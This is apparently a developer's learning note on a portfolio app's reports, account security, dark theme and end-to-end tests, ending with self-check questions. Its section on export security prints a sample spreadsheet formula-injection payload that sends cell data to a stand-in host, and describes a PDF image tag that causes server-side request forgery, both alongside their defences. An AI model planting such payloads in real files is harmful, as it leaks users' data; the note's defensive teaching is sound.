# Learning note 10: Reports and the finished app (Milestone 10)

Until now every page showed its own calculation. This milestone puts them together: a dashboard, a
report you can keep, an account page, a dark theme, a phone layout, and a test that uses the app as a
person would. Little new finance, but several ideas that decide whether people can trust the output.

Read with the code open: `app/reports/`, `app/services/report_service.py`,
`app/services/auth_service.py`, `frontend/src/index.css`, `frontend/src/theme.ts`, and
`frontend/e2e/workflow.spec.ts`.

---

## 1. One report, three formats

The easy way is three functions: one writes a PDF, one Excel, one CSV. Each fetches its own numbers,
and after a few months they disagree.

Here the work is split in two:

1. `report_service` decides **what the report says** and fills a `Report` object (sections, tables,
   charts, notes).
2. `pdf.py`, `excel.py` and `csv_files.py` only **draw** it. None of them calculates anything.

Cells hold real values, such as `Decimal("483358.10")`, and each column says what kind of value it
has. So the same cell becomes `₹4,83,358.10` in the PDF, a number you can add up in Excel, and
`483358.10` in the CSV. An integration test reads the total back from all three and compares it with
the portfolio page.

Long lists (daily values, transactions) are marked `data_only`: in Excel and CSV, not in the PDF.
Nobody reads 700 rows on paper.

## 2. A report must say how old its parts are

Holdings and performance are calculated when you download. VaR, stress and optimisation come from your
**latest saved run**, because a run has settings (horizon, seed, limits) that you chose.

That creates a risk. You run VaR on Monday, sell half the portfolio on Tuesday, and download on
Wednesday: the VaR describes a portfolio you no longer own. Every saved section therefore shows its
date, and if a transaction was recorded after the run, the report says so in the text. A missing run is
named as missing, too. A reader cannot miss what is not mentioned.

The dashboard follows the same rule. If one portfolio has a holding without a price, there is **no
combined total**, and the page names the portfolio. Adding up the others would look like a loss.

## 3. Exported text can attack the reader

A portfolio name or a note is typed by a person and later opened by a program. Two traps:

**Formula injection.** Excel runs a cell that starts with `=`, even in a CSV file. A note such as
`=HYPERLINK("http://evil.example?x="&A1, "click")` can send data away when someone opens the file.

* Excel file: text is stored with the type "string", so `=1+1` stays text.
* CSV has no types, so text starting with `= + - @` gets a leading apostrophe. Real negative numbers
  are numbers, not text, and stay as they are.

**Markup in the PDF.** ReportLab's paragraphs understand tags, including `<img src="http://...">`. A
portfolio with that name would make *our server* fetch the address. This is called server-side request
forgery. `escape()` turns the tag into ordinary text; a test uses exactly that name.

The file name is another place: it goes into an HTTP header. Only letters, digits and dashes pass.

## 4. What tests of the PDF could not see

The text tests were green: every number was in the file. Then I looked at it. The first page was
almost empty, and in the holdings table `−₹22,752.00` was cut into `−₹22,752.0` and `0` below it.
A number cut in two is a wrong number to a quick reader.

Both are fixed, and both now have a test: the first section starts on page 1, and no column is narrower
than its longest word. If a table is too wide even then (amounts in crores), it is set in smaller type.
The hyphen also became a real minus sign, because `-₹22,752` in 7-point type looked like a gain.

The lesson: **a test only checks what somebody thought of. Look at the result once, then write the test.**

## 5. Changing a password

Three decisions in `AuthService.change_password`:

* **It asks for the current password.** You are already signed in, but an unlocked laptop should not be
  enough to take over the account.
* **It ends every other session.** The usual reason for a change is that someone else may know the old
  one. That person may be signed in right now.
* **A wrong current password is not a 401.** The frontend reads 401 as "your session expired",
  refreshes and tries again. The honest code is 422: you are signed in, but this value is wrong.

"Sign out everywhere" has a limit, shown on the page: an access token already handed out works until it
expires, up to 15 minutes. It is checked by its signature, without asking the database. That is the
price of a fast, stateless token.

One more leak was closed. After signing out, the browser still held the last user's figures in its
query cache, so the next person on the same tab could see them for a moment. Signing out now clears it.

## 6. Dark mode with variables

A page says `bg-surface text-slate-900`. Those names point to CSS variables, and dark mode changes the
**values**, not the names:

```css
@theme                    { --color-slate-900: #0f172a; }   /* strongest text: nearly black */
:root[data-theme='dark']  { --color-slate-900: #eef1f5; }   /* strongest text: nearly white */
```

So "900 is the strongest text" stays true in both, and no page knows which theme is on.

Charts need more care. Colours that are easy to tell apart on white can merge on black, above all for
the 1 in 12 men who are colour-blind. The dark chart colours were chosen separately and checked with a
script that simulates colour blindness.

A four-line script in `index.html` sets the theme before the first paint. Without it, a dark page
flashes white on every load.

## 7. A test that uses the app

Unit tests check parts, integration tests check the API. Neither notices that a button does nothing.
`workflow.spec.ts` starts a real browser and does what a user does: register, sync prices, deposit, buy,
try to overspend, run the risk and optimisation pages, ask the assistant, download the reports, change
the password.

A test like this is only useful if it can run any time without doing harm:

* **Its own database**, `mini_aladdin_e2e`, rebuilt on every start. The name is fixed in the script, so
  it cannot delete your data.
* **Demo prices**, the same on every run, without asking Yahoo.
* **A stand-in for Gemini**, which uses none of your daily quota. It tests our side (the tool call, the
  number check), not the quality of the model's answers.

The same file opens all 15 pages at 375 pixels, in both themes, and fails if one is wider than the
screen. It found two. One was odd: a hidden label for screen readers inside a scrolling table. It is
positioned absolutely, so it escaped the table and made the whole page wider. The cure was one word:
`relative`.

**Not covered:** training the ML models (it needs MLflow and minutes of work), other browsers, and a real
phone. A narrow window is not a phone: it has no touch keyboard.

---

## Self-check questions

1. Why does the CSV keep `-483358.10` unchanged but turn the note `-1` into `'-1`?
2. You run VaR, record a purchase, and reverse it. Is the run now marked as outdated? Should it be?
3. The PDF, Excel and CSV all show the same wrong total. Which file do you open first?
4. Why is there no combined total when one price is missing, but the cash total is still shown?
5. You press "Sign out everywhere" on your phone. Why might the laptop still show a page 10 minutes
   later? What would it cost to close that gap?
6. The browser test uses a stand-in for Gemini. Name one real failure it can never find.
7. Why must the test database's name not come from the `.env` file?
